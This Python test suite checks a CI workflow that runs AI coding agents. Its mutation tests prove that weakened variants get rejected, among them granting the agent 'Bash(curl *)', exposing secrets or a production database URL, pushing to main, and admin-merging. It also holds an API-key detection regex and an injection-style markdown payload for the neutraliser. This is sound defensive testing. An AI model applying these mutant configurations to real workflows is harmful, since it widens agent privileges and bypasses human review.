            (artefact / "pr-body.md").write_text("body\n")
            work = tmp / "work"
            work.mkdir()
            env = {"PATH": os.defpath, "RUNNER_TEMP": str(tmp / "runner"), "ISSUE_BODY": "The body a human labelled.\n"}
            for st in (issue_step(BASE), review_input_step(BASE)):
                proc = run_bash(st["run"], work, env)
                self.assertEqual(proc.returncode, 0, proc.stderr)
            self.assertEqual(sorted(p.name for p in (work / ".agent-review").iterdir()),
                             ["agent.patch", "issue-body.md"])
            self.assertEqual((work / ".agent-review/issue-body.md").read_text(), "The body a human labelled.\n")


class SynthesisComment(Checker):
    """publish posts one comment, the synthesis, made inert; and opens the
    pull request ready only when the synthesis says so."""

    # What a model could write into a body, and the ordinary markdown that
    # must render the same once it has been through the neutraliser.
    PAYLOAD = ("## Review\n\n![x](https://e.invalid/i.png) <img src=https://e.invalid/i.png> "
               "<picture><source srcset=u></picture> cc @octocat\n\n```bash\nmake test\n```\n\n"
               "See [the doc](https://e.invalid/d) or write to a@b.com.\n")
    INERT = ("## Review\n\n!\\[x](https://e.invalid/i.png) &lt;img src=https://e.invalid/i.png> "
             "&lt;picture>&lt;source srcset=u>&lt;/picture> cc @​octocat\n\n```bash\nmake test\n```\n\n"
             "See [the doc](https://e.invalid/d) or write to a@b.com.\n")
    PR = ["pr", "comment", "https://example.invalid/pr/9"]

    def comment_step(self, workflow):
        return next(s for s in job_steps(workflow, "publish") if "gh pr comment" in str(s.get("run", "")))

    def run_posting(self, run, artefacts, **env_values):
        """Run publish steps against the real neutraliser, from a copy of the
        checkout's .github/, with each artefact holding PAYLOAD. Returns the gh
        calls, each with the text of the body file it named."""
        with tempfile.TemporaryDirectory() as tmp:
            (Path(tmp) / ".github").mkdir()
            shutil.copy(ROOT / ".github/agent-neutralise", Path(tmp) / ".github/agent-neutralise")
            for artefact in artefacts:
                (Path(tmp) / artefact).parent.mkdir(parents=True, exist_ok=True)
                (Path(tmp) / artefact).write_text(self.PAYLOAD)
            composed = env_values.pop("_composed", None)
            if composed is not None:
                (Path(tmp) / ".agent-pr").mkdir(exist_ok=True)
                (Path(tmp) / ".agent-pr/pr-body.md").write_text(composed)
            (Path(tmp) / "runner").mkdir()
            calls = Path(tmp) / "calls"
            env = {"PATH": tool_path("python3"), "GH_CALLS": str(calls), "RUNNER_TEMP": str(Path(tmp) / "runner"),
                   "GITHUB_OUTPUT": str(Path(tmp) / "output"),
                   "PR_URL": "https://example.invalid/pr/9", **env_values}
            proc = run_bash(run, tmp, env, prefix=FAKE_GH)
            self.assertEqual(proc.returncode, 0, proc.stderr)
            out = []
            for line in calls.read_text().splitlines():
                args = line.split("\0")[:-1]
                if "--body-file" in args:
                    body = Path(args[args.index("--body-file") + 1])
                    self.assertTrue(str(body).startswith(env["RUNNER_TEMP"]), body)
                    args = args + [body.read_text()]
                out.append(args)
            return out

    BOTH = [".agent-pr/pr-body.md", ".agent-synthesis/synthesis.md"]

    def create(self, **env_values):
        """The real `neutralise` and `pr` steps, with a fake gh: the one
        `gh pr create` call, its body file's text appended."""
        # Not re-parented unless a case says so: `base` writes `false` on every
        # run that reaches this step without moving the parent.
        env_values = dict({"REPARENTED": "false", "RENUMBERED": "false"}, **env_values)
        calls = self.run_posting(opening_runs(BASE), self.BOTH,
                                 BASE="main", BRANCH="agent/issue-1-2", ISSUE_TITLE="t", **env_values)
        self.assertEqual(len(calls), 1, calls)
        self.assertEqual(calls[0][:2], ["pr", "create"])
        self.assertEqual(calls[0][calls[0].index("--head") + 1], "agent/issue-1-2")
        return calls[0]

    def test_every_body_publish_posts_is_neutralised_first(self):
        """An image, raw HTML and a mention in the pull request body and in the
        synthesis come out inert; headings, a fence, a link and an e-mail
        address do not change."""
        calls = self.run_posting(step(BASE, "publish", "neutralise")["run"] + self.comment_step(BASE)["run"],
                                 self.BOTH)
        self.assertEqual(len(calls), 1, calls)
        self.assertEqual(calls[0][:4], self.PR + ["--body-file"])
        self.assertTrue(calls[0][4].endswith("/posted-synthesis.md"), calls[0])
        self.assertEqual(calls[0][5], self.INERT)
        self.assertEqual(self.create(RUNTIME="claude", FINISHED="true", REVIEW_DRAFT="false")[-1], self.INERT)

    def test_publish_drafts_exactly_an_opencode_run_an_unfinished_one_or_one_the_synthesis_drafts(self):
        """One rule: OpenCode wrote it, the model step did not finish, or the
        synthesis does not say `false` — absent counts as not finished, and as
        a draft. A finished Claude Code run the synthesis says is ready opens
        ready for review: the allow case."""
        for runtime, finished, draft_verdict, draft in (
                ("claude", "true", "false", False), ("openrouter", "true", "false", True),
                ("claude", "false", "false", True), ("openrouter", "false", "false", True),
                ("claude", "True", "false", True), ("claude", "", "false", True),
                ("claude", "true", "true", True), ("claude", "true", "", True), ("claude", "true", "False", True)):
            with self.subTest(runtime=runtime, finished=finished, review_draft=draft_verdict):
                call = self.create(RUNTIME=runtime, FINISHED=finished, REVIEW_DRAFT=draft_verdict)
                self.assertEqual("--draft" in call, draft)
                self.assertEqual(call[-1], self.INERT)
        # `base` re-parented the candidate: a draft whatever else holds, and
        # anything but `false`, absent included, drafts.
        for reparented, draft in (("true", True), ("", True), ("False", True), ("false", False)):
            with self.subTest(reparented=reparented):
                call = self.create(RUNTIME="claude", FINISHED="true", REVIEW_DRAFT="false", REPARENTED=reparented)
                self.assertEqual("--draft" in call, draft)

    def test_a_finished_run_opens_ready_for_review_closing_its_issue(self):
        """End to end on the real steps: `body` composes, publish posts it. A
        finished single-issue run the synthesis says is ready opens a pull
        request that is not a draft, whose one live closing line is the
        lane's, for the event's issue."""
        compose = step(BASE, "body", "compose")
        with tempfile.TemporaryDirectory() as tmp:
            t = Path(tmp)
            (t / "agent").mkdir()
            (t / "agent/pr-body.md").write_text("Body. Closes #99, and **Fixes** #3.\n")
            env = {"PATH": tool_path("python3"), "RUNNER_TEMP": tmp, "GITHUB_OUTPUT": str(t / "out"),
                   "ISSUE_NUMBER": "29", "FINISHED": "true", "MODEL_OUTCOME": "success", "STOP_REASON": "",
                   "REPRODUCTION": "false"}
            result = run_bash(compose["run"], ROOT, env)
            self.assertEqual(result.returncode, 0, result.stderr)
            composed = (t / "body/pr-body.md").read_text()
        calls = self.run_posting(opening_runs(BASE), [".agent-synthesis/synthesis.md"], RUNTIME="claude",
                                 FINISHED="true", REVIEW_DRAFT="false", REPARENTED="false", RENUMBERED="false",
                                 BASE="main",
                                 BRANCH="agent/issue-29-1",
                                 ISSUE_TITLE="t", _composed=composed)
        self.assertNotIn("--draft", calls[0])
        posted = calls[0][-1]
        live = [ln for ln in posted.splitlines() if ln.startswith(("Closes", "Fixes", "Resolves"))]
        self.assertEqual(live, ["Closes #29"], posted)
        self.assertIn("refs #99", posted)

    def test_publish_mutants_are_rejected(self):
        def needs_agent_only(wf):
            wf["jobs"]["publish"]["needs"] = "agent"

        def always(wf):
            wf["jobs"]["publish"]["if"] = "${{ always() && needs.route.outputs.ready == 'true' }}"

        def no_lots_verdict(wf):
            wf["jobs"]["publish"]["if"] = wf["jobs"]["publish"]["if"].replace(
                " && needs.lots.result == 'success'", "")

        def no_synthesis_verdict(wf):
            wf["jobs"]["publish"]["if"] = wf["jobs"]["publish"]["if"].replace(
                " && needs.synthesis.result == 'success'", "")

        def disjunction(wf):
            wf["jobs"]["publish"]["if"] = wf["jobs"]["publish"]["if"].replace(" }}", " || true }}")

        def edit(old, new):
            def mutate(wf):
                st = self.comment_step(wf)
                self.assertIn(old, st["run"])
                st["run"] = st["run"].replace(old, new, 1)
            mutate.__name__ = new[:40]
            return mutate

        def second_call(wf):
            self.comment_step(wf)["run"] += 'gh pr comment "$PR_URL" --body-file "$RUNNER_TEMP/posted-synthesis.md"\n'

        def an_inline_comment(wf):
            self.comment_step(wf)["run"] = 'gh pr comment "$PR_URL" --body "No automated review."\n'

        def before_create(wf):
            order = job_steps(wf, "publish")
            post = self.comment_step(wf)
            order.remove(post)
            order.insert(order.index(step(wf, "publish", "pr")), post)

        def synthesis_as_pr_body(wf):
            st = step(wf, "publish", "neutralise")
            st["run"] = st["run"].replace("< .agent-pr/pr-body.md", "< .agent-synthesis/synthesis.md", 1)

        def synthesis_unneutralised(wf):
            st = step(wf, "publish", "neutralise")
            st["run"] = "".join(ln for ln in st["run"].splitlines(True) if "synthesis" not in ln)

        def no_body_verdict(wf):
            wf["jobs"]["publish"]["if"] = wf["jobs"]["publish"]["if"].replace(
                " && needs.body.result == 'success'", "")

        def body_unawaited(wf):
            wf["jobs"]["publish"]["needs"] = [n for n in wf["jobs"]["publish"]["needs"] if n != "body"]

        def synthesis_unawaited(wf):
            wf["jobs"]["publish"]["needs"] = [n for n in wf["jobs"]["publish"]["needs"] if n != "synthesis"]

        def the_implementers_file(wf):
            st = self.comment_step(wf)
            st["run"] = re.sub(r"--body-file \S+", "--body-file .agent/review.md", st["run"], count=1)

        def review_downloaded(wf):
            job_steps(wf, "publish").insert(1, {"uses": next(s["uses"] for s in job_steps(wf, "publish")
                                                            if "download-artifact" in str(s.get("uses", ""))),
                                                "with": {"name": "review-opus-c1", "path": ".agent-review"}})

        def synthesis_in_the_body_dir(wf):
            next(s for s in job_steps(wf, "publish")
                 if (s.get("with") or {}).get("name") == "synthesis")["with"]["path"] = ".agent-pr"

        def synthesis_unscanned(wf):
            st = named(wf, "publish", "Refuse a credential shape in .agent/ and the verified diff")
            st["run"] = st["run"].replace(" .agent-synthesis", "", 1)

        def comment_on_a_condition(wf):
            self.comment_step(wf)["if"] = "${{ !cancelled() }}"

        def comment_removed(wf):
            job_steps(wf, "publish").remove(self.comment_step(wf))

        self.cases(((needs_agent_only, "waits for route, every implementer"),
                    (always, "publishes only after the agent succeeded"),
                    (no_lots_verdict, "publishes only after the agent succeeded"),
                    (no_body_verdict, "publishes only after the agent succeeded"),
                    (no_synthesis_verdict, "publishes only after the agent succeeded"),
                    (body_unawaited, "waits for route, every implementer, `lots`, `body`"),
                    (synthesis_unawaited, "waits for route, every implementer, `lots`, `body`"),
                    (disjunction, "publishes only after the agent succeeded"),
                    (edit('"$PR_URL" --body-file', '"$OTHER_PR" --body-file'), "comments only the neutralised"),
                    (edit('--body-file "$RUNNER_TEMP/posted-synthesis.md"', "--body-file -"),
                     "comments only the neutralised"),
                    (edit('--body-file "$RUNNER_TEMP/posted-synthesis.md"', "--body-file .agent-synthesis/synthesis.md"),
                     "comments only the neutralised"),
                    (edit('--body-file "$RUNNER_TEMP/posted-synthesis.md"',
                          '--body-file "$RUNNER_TEMP/posted-synthesis.md" --edit-last'), "comments only the neutralised"),
                    (second_call, "publish posts one comment, the synthesis"),
                    (an_inline_comment, "publish posts one comment, the synthesis"),
                    (the_implementers_file, "only as patch, PR body or review data"),
                    (before_create, "the synthesis comment in `publish` follows `gh pr create`"),
                    (synthesis_as_pr_body, "makes the pull request body and the synthesis inert"),
                    (synthesis_unneutralised, "makes the pull request body and the synthesis inert"),
                    (review_downloaded, "publish downloads the final candidate, the synthesis, the composed body"),
                    (synthesis_in_the_body_dir, "publish downloads the final candidate, the synthesis"),
                    (synthesis_unscanned, "scans .agent/ and the verified diff as text"),
                    (comment_on_a_condition, "on the implicit success()"),
                    (comment_removed, "publish posts one comment, the synthesis")))

    def test_publish_ready_while_the_synthesis_says_draft_is_rejected(self):
        def pr(wf):
            return step(wf, "publish", "pr")

        def verdict_ignored(wf):
            pr(wf)["run"] = pr(wf)["run"].replace(' || [ "$REVIEW_DRAFT" != "false" ]', "", 1)

        def verdict_from_the_gate(wf):
            pr(wf)["env"]["REVIEW_DRAFT"] = "${{ needs.final-verify.outputs.gate }}"

        def degraded_only(wf):
            pr(wf)["env"]["REVIEW_DRAFT"] = "${{ needs.synthesis.outputs.degraded }}"

        def read_elsewhere(wf):
            self.comment_step(wf).setdefault("env", {})["DRAFT"] = "${{ needs.synthesis.outputs.draft }}"

        def fails_open(wf):
            pr(wf)["run"] = pr(wf)["run"].replace('[ "$REVIEW_DRAFT" != "false" ]', '[ "$REVIEW_DRAFT" = "true" ]', 1)

        drafts = "publish opens a draft exactly when the runtime is openrouter, the run did not finish, the synthesis"
        self.cases(((verdict_ignored, drafts), (verdict_from_the_gate, "takes the unfinished state"),
                    (degraded_only, "takes the unfinished state"),
                    (read_elsewhere, "publish reads the draft verdict from the synthesis job's output"),
                    (fails_open, "publish's pull request step, run, opens a draft exactly when")))

    def test_publish_structure_mutants_are_rejected(self):
        def no_cap(wf):
            step(wf, "publish", "cap")["run"] = "true\n"

        def draft_everywhere(wf):
            st = step(wf, "publish", "pr")
            st["run"] = st["run"].replace("gh pr create --base", "gh pr create --draft --base")

        def no_draft(wf):
            st = step(wf, "publish", "pr")
            st["run"] = st["run"].replace("gh pr create --draft ", "gh pr create ")

        def swapped(wf):
            st = step(wf, "publish", "pr")
            st["run"] = st["run"].replace('"$RUNTIME" = "openrouter"', '"$RUNTIME" = "claude"')

        def unfinished_not_drafted(wf):
            st = step(wf, "publish", "pr")
            st["run"] = st["run"].replace(' || [ "$FINISHED" != "true" ]', "")

        def outcome_from_a_file(wf):
            step(wf, "publish", "pr")["env"]["FINISHED"] = "${{ needs.agent.outputs.collect_problem }}"

        def outcome_from_one_implementer(wf):
            step(wf, "publish", "pr")["env"]["FINISHED"] = "${{ needs.agent.outputs.finished }}"

        def body_from_implementer(wf):
            st = step(wf, "publish", "neutralise")
            st["run"] = st["run"].replace("< .agent-pr/pr-body.md", "< .agent/pr-body.md")

        def lots_body_always(wf):
            del next(s for s in job_steps(wf, "publish") if (s.get("with") or {}).get("name") == "agent-lots")["if"]

        def bodies_swapped(wf):
            single, epic = [s for s in job_steps(wf, "publish") if (s.get("with") or {}).get("path") == ".agent-pr"]
            single["with"]["name"], epic["with"]["name"] = "agent-lots", "agent-body"

        def body_download_ignorable(wf):
            next(s for s in job_steps(wf, "publish")
                 if (s.get("with") or {}).get("name") == "agent-body")["continue-on-error"] = True

        def push_main(wf):
            st = named(wf, "publish", "Push the verified commit to a literal agent ref")
            st["run"] += 'git push origin "$COMMIT:refs/heads/main"\n'

        def pr_merge(wf):
            step(wf, "publish", "pr")["run"] += 'gh pr merge "$url" --admin\n'

        def candidate_unheld(wf):
            js = job_steps(wf, "publish")
            js.remove(next(s for s in js if (s.get("env") or {}).get("ARTIFACT")))

        def candidate_held_loosely(wf):
            st = next(s for s in job_steps(wf, "publish") if (s.get("env") or {}).get("ARTIFACT"))
            st["run"] = st["run"].replace(' && [ "$ARTIFACT" != candidate-conflict ]', "", 1)

        def candidate_by_another_name(wf):
            next(s for s in job_steps(wf, "publish")
                 if (s.get("with") or {}).get("path") == ".agent")["with"]["name"] = "agent-patch"

        def pr_failure_unsaid(wf):
            js = job_steps(wf, "publish")
            js.remove(step(wf, "publish", "pr-failed"))

        def problem_without_the_push(wf):
            wf["jobs"]["publish"]["outputs"]["problem"] = wf["jobs"]["publish"]["outputs"]["problem"].replace(
                " || steps.push.outputs.problem", "")

        self.cases(((no_cap, "publish re-checks the open-PR cap"),
                    (draft_everywhere, "opens a draft exactly when"),
                    (no_draft, "opens a draft exactly when"), (swapped, "opens a draft exactly when"),
                    (unfinished_not_drafted, "opens a draft exactly when"),
                    (outcome_from_a_file, "takes the unfinished state from the implementers' job outputs"),
                    (outcome_from_one_implementer, "takes the unfinished state from the implementers' job outputs"),
                    (body_from_implementer, "uses artifact `.agent/pr-body.md` only as patch"),
                    (lots_body_always, "opens an epic with the body `lots` composed, and one issue"),
                    (bodies_swapped, "opens an epic with the body `lots` composed, and one issue"),
                    (body_download_ignorable, "opens an epic with the body `lots` composed, and one issue"),
                    (push_main, "under refs/heads/agent/"),
                    (pr_merge, "runs only known gh commands"),
                    (candidate_unheld, "holds the synthesis' artefact name to the lane's five candidates"),
                    (candidate_held_loosely, "holds the synthesis' artefact name to the lane's five candidates"),
                    (candidate_by_another_name, "publish downloads the final candidate"),
                    (pr_failure_unsaid, "says why the pull request could not be opened"),
                    (problem_without_the_push, "publish's problem output carries")))


class ReviewLoop(Checker):
    """Review before publish (docs/agent-loop.md § Review before publish):
    each rule of its graph, its sandboxes, its gates, its classifiers and its
    synthesis turned red by a mutant of the checked-in workflow — and red for
    that rule, not for another."""

    KEY_SHAPE = "shape='(^|[^A-Za-z0-9_-])sk-(ant|or)-[A-Za-z0-9._~+/=-]{8,}'"
    SANITIZE_NAME = "Re-prepend system bin dirs to PATH"
    # The graph's edges, as agent-workflows.test.sh holds them.
    EDGES = {"review-c1": ("route", "agent", "agent-opencode", "agent-epic"),
             "openrouter-c1": ("route", "agent", "agent-opencode", "agent-epic"),
             "openrouter-refute-c1": ("route", "review-c1", "openrouter-c1"),
             "referee-c1": ("route", "review-c1", "openrouter-c1", "openrouter-refute-c1"),
             "classify-c1": ("referee-c1", "openrouter-c1"), "review-c2": ("route", "classify-c1"),
             "referee-c2": ("route", "referee-c1", "classify-c1", "review-c2"),
             "classify-c2": ("referee-c2",), "review-c3": ("route", "classify-c2"),
             "referee-c3": ("route", "referee-c2", "classify-c2", "review-c3"),
             "final-verify-select": ("referee-c1", "referee-c2", "referee-c3", "agent"),
             "final-verify-pins": ("final-verify-select",), "final-verify-gate": ("final-verify-select",),
             "final-verify-fallback": ("final-verify-select", "final-verify-pins", "final-verify-gate"),
             "final-verify": ("final-verify-select", "final-verify-pins", "final-verify-gate",
                              "final-verify-fallback", "referee-c3", "agent"),
             "conflict-resolve": ("route", "final-verify"),
             "review-conflict": ("route", "final-verify", "conflict-resolve"),
             "final-verify-conflict-select": ("final-verify", "conflict-resolve", "review-conflict"),
             "final-verify-conflict-gate": ("final-verify-select", "final-verify", "final-verify-conflict-select"),
             "final-verify-conflict": ("final-verify-pins", "final-verify-conflict-select",
                                       "final-verify-conflict-gate", "conflict-resolve"),
             "synthesis": LOOP_JOBS, "body": ("synthesis",), "lots": ("synthesis",)}

    def run_mutants(self, cases, jobs=(None,)):
        for job in jobs:
            for mutate, expect in cases:
                with self.subTest(job=job, mutation=mutate.__name__):
                    workflow = copy.deepcopy(BASE)
                    if job is None:
                        mutate(workflow)
                        expected = expect
                    else:
                        mutate(workflow, job)
                        expected = expect % {"job": job}
                    self.assertNotEqual(workflow, BASE, "the mutant changed nothing")
                    self.assert_fails_with(workflow, expected)

    @staticmethod
    def js(w, job):
        return w["jobs"][job]["steps"]

    @staticmethod
    def claude(w, job):
        return next(s for s in w["jobs"][job]["steps"] if "claude-code-action" in str(s.get("uses", "")))

    def model_at(self, w, job):
        return next(i for i, s in enumerate(self.js(w, job)) if "claude-code-action" in str(s.get("uses", "")))

    @staticmethod
    def needs(w, job):
        n = w["jobs"][job].get("needs")
        n = [n] if isinstance(n, str) else list(n or [])
        w["jobs"][job]["needs"] = n
        return n

    def edit_after_model(self, w, job, edit):
        """`edit(line) -> line or None` on every run line after the model step."""
        for s in self.js(w, job)[self.model_at(w, job) + 1:]:
            if "run" in s:
                kept = [x for x in (edit(line) for line in s["run"].splitlines()) if x is not None]
                s["run"] = "\n".join(kept) + "\n" if kept else "true\n"

    def claude_copy(self):
        return copy.deepcopy(self.claude(BASE, "review-c1"))

    TRUSTED = "$RUNNER_TEMP/trusted/tree/.github/"

    # --- the graph -----------------------------------------------------------
    def test_an_edge_of_the_loop_cut_is_rejected(self):
        for job, needs in self.EDGES.items():
            for need in needs:
                with self.subTest(job=job, need=need):
                    workflow = copy.deepcopy(BASE)
                    self.needs(workflow, job).remove(need)
                    self.assert_fails_with(workflow, "job `%s` runs after" % job)

    def test_a_loop_condition_widened_or_narrowed_is_rejected(self):
        """Each job's whole condition: a referee under the kill switch, on a
        salvaged build or past a failed review, a gate skipped on a salvaged
        build, a synthesis that ran past a cancellation."""
        def drop(clause):
            def mutate(w, job):
                cond = " ".join(str(w["jobs"][job]["if"]).split())
                self.assertIn(clause, cond)
                w["jobs"][job]["if"] = cond.replace(" && " + clause, "", 1)
            mutate.__name__ = "drop " + clause[:30]
            return mutate

        def always(w, job):
            w["jobs"][job]["if"] = str(w["jobs"][job]["if"]).replace("!cancelled()", "always()", 1)

        def finished_too(w, job):
            w["jobs"][job]["if"] = str(w["jobs"][job]["if"]).replace(
                " }}", " && (needs.agent.outputs.finished || needs.agent-opencode.outputs.finished || "
                       "needs.agent-epic.outputs.finished) == 'true' }}", 1)

        cond = "job `%(job)s` runs on exactly its condition in the review loop"
        self.run_mutants(((drop("needs.route.outputs.cycles != '0'"), cond),
                          (drop("needs.review-c1.result == 'success'"), cond)), ("referee-c1", "openrouter-refute-c1"))
        self.run_mutants(((drop("(needs.agent.outputs.finished || needs.agent-opencode.outputs.finished || "
                                "needs.agent-epic.outputs.finished) == 'true'"), cond),),
                         ("referee-c1", "openrouter-refute-c1", "conflict-resolve"))
        self.run_mutants(((always, cond),), ("synthesis", "review-c2", "referee-c3", "final-verify-conflict"))
        self.run_mutants(((finished_too, cond),), ("final-verify", "synthesis"))

    def test_a_further_cycle_not_the_classifiers_call_is_rejected(self):
        def review_ungated(w, job):
            prev = "classify-c%d" % (int(job[-1]) - 1)
            w["jobs"][job]["if"] = str(w["jobs"][job]["if"]).replace(
                "needs.%s.outputs.next == 'true'" % prev, "needs.route.outputs.ready == 'true'")

        def verdict_hardwired(w, job):
            w["jobs"]["classify-c%d" % (int(job[-1]) - 1)]["outputs"]["next"] = "true"

        def verdict_from_the_referee(w, job):
            n = int(job[-1]) - 1
            w["jobs"]["classify-c%d" % n]["outputs"]["next"] = "${{ needs.referee-c%d.outputs.next }}" % n

        self.run_mutants(((review_ungated, "job `%(job)s` runs only when the classifier says a further cycle"),
                          (verdict_hardwired, "decides the next cycle by the tested script alone"),
                          (verdict_from_the_referee, "decides the next cycle by the tested script alone")),
                         ("review-c2", "review-c3"))

    # --- the referees and the conflict resolution: agent's sandbox ----------
    def test_a_referee_outside_agents_sandbox_is_rejected(self):
        def writes(w, job):
            w["jobs"][job]["permissions"] = {"contents": "write"}

        def pull_requests_write(w, job):
            w["jobs"][job]["permissions"] = {"contents": "read", "pull-requests": "write"}

        def curl(w, job):
            st = self.claude(w, job)
            st["with"]["claude_args"] = re.sub(r'(--allowedTools\s+"[^"]*)"', r'\1,Bash(curl *)"',
                                               st["with"]["claude_args"], count=1)

        def fence_off(w, job):
            self.claude(w, job)["with"]["settings"] = '{"permissions":{"blockReadsOutsideWorkingDirectories":false}}'

        def wider_reach(w, job):
            self.claude(w, job)["with"]["claude_args"] += " --add-dir /"

        def router_key(w, job):
            next(s for s in self.js(w, job) if "run" in s).setdefault("env", {})["K"] = \
                "${{ secrets.OPENROUTER_API_KEY }}"

        def a_service(w, job):
            w["jobs"][job]["services"] = {"db": {"image": "postgres@sha256:" + "0" * 64}}

        def model_env(w, job):
            self.claude(w, job).setdefault("env", {})["DATABASE_URL"] = "postgres://x@db.example.com/prod"

        # The model step carries continue-on-error (the salvage, decided by
        # `finished`); losing it is what would be the regression now.
        def model_carried_on(w, job):
            del self.claude(w, job)["continue-on-error"]

        def on_the_dev_model(w, job):
            st = self.claude(w, job)
            st["with"]["claude_args"] = st["with"]["claude_args"].replace(
                "${{ env.AGENT_REVIEW_MODEL }}", "${{ env.AGENT_DEV_MODEL }}", 1)

        def checkout_moved(w, job):
            step(w, job, "aside")["run"] = step(w, job, "aside")["run"].replace(
                'test "$(git rev-parse HEAD)" = "$BASE"\n', "", 1)

        self.run_mutants(((writes, "job `%(job)s` holds exactly contents: read"),
                          (pull_requests_write, "job `%(job)s` declares no write permission"),
                          (curl, "`%(job)s`'s --allowedTools are exactly agent's grant"),
                          (fence_off, "the model step's inline settings in `%(job)s` are exactly"),
                          (wider_reach, "the model step in `%(job)s` passes only"),
                          (router_key, "job `%(job)s` references exactly the secrets it may hold"),
                          (a_service, "job `%(job)s` starts no service containers"),
                          (model_env, "the model step in `%(job)s` is `model`, on the implicit success(), handed"),
                          (model_carried_on, "the model step in `%(job)s` is `model`, on the implicit success()"),
                          (on_the_dev_model, "the Claude step in `%(job)s` runs its role's model"),
                          (checkout_moved, "job `%(job)s` sets the base aside straight after the checkout")),
                         SANDBOX_JOBS)

    def test_a_candidate_stamped_where_the_model_could_reach_is_rejected(self):
        """`good` is stamped by a step after the model, on the base's scripts
        set aside before the checkout could hold model-written code (the aside
        pattern)."""
        def boundary_from_the_checkout(w, job):
            self.edit_after_model(w, job, lambda line: line.replace(self.TRUSTED + "agent-write-boundary",
                                                                    ".github/agent-write-boundary"))

        def set_aside_too_late(w, job):
            js = self.js(w, job)
            st = step(w, job, "aside")
            js.remove(st)
            js.insert(self.model_at(w, job) + 1, st)

        def without(script):
            def mutate(w, job):
                self.edit_after_model(w, job, lambda line: None if self.TRUSTED + script in line else line)
            mutate.__name__ = "without " + script
            return mutate

        def no_tripwire(w, job):
            self.edit_after_model(w, job, lambda line: None if line.strip() == self.KEY_SHAPE else line)

        def uploaded_before_the_stamp(w, job):
            js = self.js(w, job)
            up = next(s for s in js if str((s.get("with") or {}).get("name", "")).startswith("candidate-")
                      and str(s.get("uses", "")).startswith("actions/upload-artifact@"))
            js.remove(up)
            js.insert(self.model_at(w, job) + 1, up)

        def no_sanitiser(w, job):
            js = self.js(w, job)
            js.remove(next(s for s in js if s.get("name") == self.SANITIZE_NAME))

        def uploaded_whatever_the_stamp(w, job):
            # The candidate uploaded on any non-cancelled run: a stamp step
            # that failed before deleting an invalid patch would ship it.
            up = next(s for s in self.js(w, job) if str((s.get("with") or {}).get("name", "")).startswith("candidate-")
                      and str(s.get("uses", "")).startswith("actions/upload-artifact@"))
            up["if"] = "${{ !cancelled() }}"

        def stamp_ignorable(w, job):
            step(w, job, "good")["continue-on-error"] = True

        def invalid_not_refused(w, job):
            js = self.js(w, job)
            js.remove(next(s for s in js if s.get("name") == "Refuse an invalid candidate"))

        def the_deny_list_kept(w, job):
            st = step(w, job, "prepare")
            st["run"] = st["run"].replace('rm -f "$RUNNER_TEMP/epic/claims-deny.json"\n', "", 1)

        def manifest_of_another_cycle(w, job):
            st = step(w, job, "good")
            st["run"] = re.sub(r"manifest --dir \"\$OUT\" --cycle \S+", 'manifest --dir "$OUT" --cycle 9', st["run"], count=1)

        self.run_mutants(((boundary_from_the_checkout,
                           "job `%(job)s` runs nothing from the checkout's .github/ once it may hold model-written code"),
                          (set_aside_too_late, "job `%(job)s` sets the base's boundary, allowlist, migration check"),
                          (without("agent-write-boundary"), "job `%(job)s` stamps its candidate with the write boundary"),
                          (without("agent-migration-check"),
                           "job `%(job)s` stamps its candidate with the migration check"),
                          (without("agent-plan-epic"), "job `%(job)s` stamps its candidate with the epic attribution"),
                          (no_tripwire, "job `%(job)s` scans its candidate for a key shape after the model"),
                          (uploaded_before_the_stamp, "job `%(job)s` uploads its candidate once"),
                          (no_sanitiser, "job `%(job)s` sanitises the environment by agent's exact step"),
                          (uploaded_whatever_the_stamp, "job `%(job)s` uploads its candidate once"),
                          (stamp_ignorable, "no step of `%(job)s` but the model and its diagnostics can fail"),
                          (invalid_not_refused, "job `%(job)s` fails when its candidate was stamped invalid"),
                          (the_deny_list_kept, "job `%(job)s` deletes route's claim deny-list"),
                          (manifest_of_another_cycle, "job `%(job)s` stamps its candidate's manifest after the model")),
                         SANDBOX_JOBS)

    def test_a_referee_settling_findings_it_was_not_handed_is_rejected(self):
        def ledger_elsewhere(w, job):
            st = step(w, job, "ledger")
            st["run"] = st["run"].replace('--findings "$RUNNER_TEMP/trusted/findings.json"',
                                          "--findings .agent-referee/findings.json", 1)

        def ledger_of_another_cycle(w, job):
            st = step(w, job, "ledger")
            st["run"] = re.sub(r"ledger (.*) --cycle \S+", r"ledger \1 --cycle 9", st["run"], count=1)

        def rendered_after(w, job):
            js = self.js(w, job)
            st = step(w, job, "prepare")
            js.remove(st)
            js.insert(self.model_at(w, job) + 1, st)

        def renamed(w, job):
            up = next(s for s in self.js(w, job) if (s.get("with") or {}).get("name") == "candidate-c" + job[-1])
            up["with"]["name"] = "candidate-c%d" % (int(job[-1]) % 3 + 1)

        self.run_mutants(((ledger_elsewhere, "job `%(job)s` normalises the model's ledger"),
                          (ledger_of_another_cycle, "job `%(job)s` normalises the model's ledger"),
                          (rendered_after, "job `%(job)s` renders its findings as quoted data before the model"),
                          (renamed, "job `%(job)s` uploads its candidate once, as `candidate-c")),
                         REFEREE_JOBS)

    # --- the gates: model-free, gate.yml's gate, a runner per unit ------------
    def test_a_gate_leg_weakened_is_rejected(self):
        def with_a_model(w, job):
            self.js(w, job).append(self.claude_copy())

        def writes(w, job):
            w["jobs"][job]["permissions"] = {"contents": "write"}

        def harness_dropped(w, job):
            self.js(w, job).remove(step(w, job, "gate-harness"))

        def gate_ready_dropped(w, job):
            self.js(w, job).remove(step(w, job, "gate-ready"))

        def target_moved(w, job):
            step(w, job, "gate")["working-directory"] = "src"

        def target_with_env(w, job):
            step(w, job, "gate")["env"]["CI"] = "false"

        def target_fixed(w, job):
            step(w, job, "gate")["run"] = "make all\n"

        def harness_for_every_unit(w, job):
            del step(w, job, "gate-harness")["if"]

        def target_for_the_harness_too(w, job):
            del step(w, job, "gate")["if"]

        def pins_in_a_leg(w, job):
            self.js(w, job).append(copy.deepcopy(step(BASE, "final-verify-pins", "pins")))

        def gate_ignorable(w, job):
            step(w, job, "gate")["continue-on-error"] = True

        def checkout_script_after_apply(w, job):
            self.js(w, job).append({"name": "mutant", "run": "python3 -I .github/agent-review-cycle --help\n"})

        def a_model_key(w, job):
            step(w, job, "gate").setdefault("env", {})["K"] = "${{ secrets.ANTHROPIC_API_KEY }}"

        def gate_unbounded(w, job):
            del step(w, job, "gate")["timeout-minutes"]

        def harness_too_long(w, job):
            step(w, job, "gate-harness")["timeout-minutes"] = 60

        def parent_after_the_apply(w, job):
            js = self.js(w, job)
            st = step(w, job, "parent")
            js.remove(st)
            js.insert(js.index(step(w, job, "apply")) + 1, st)

        def no_parent(w, job):
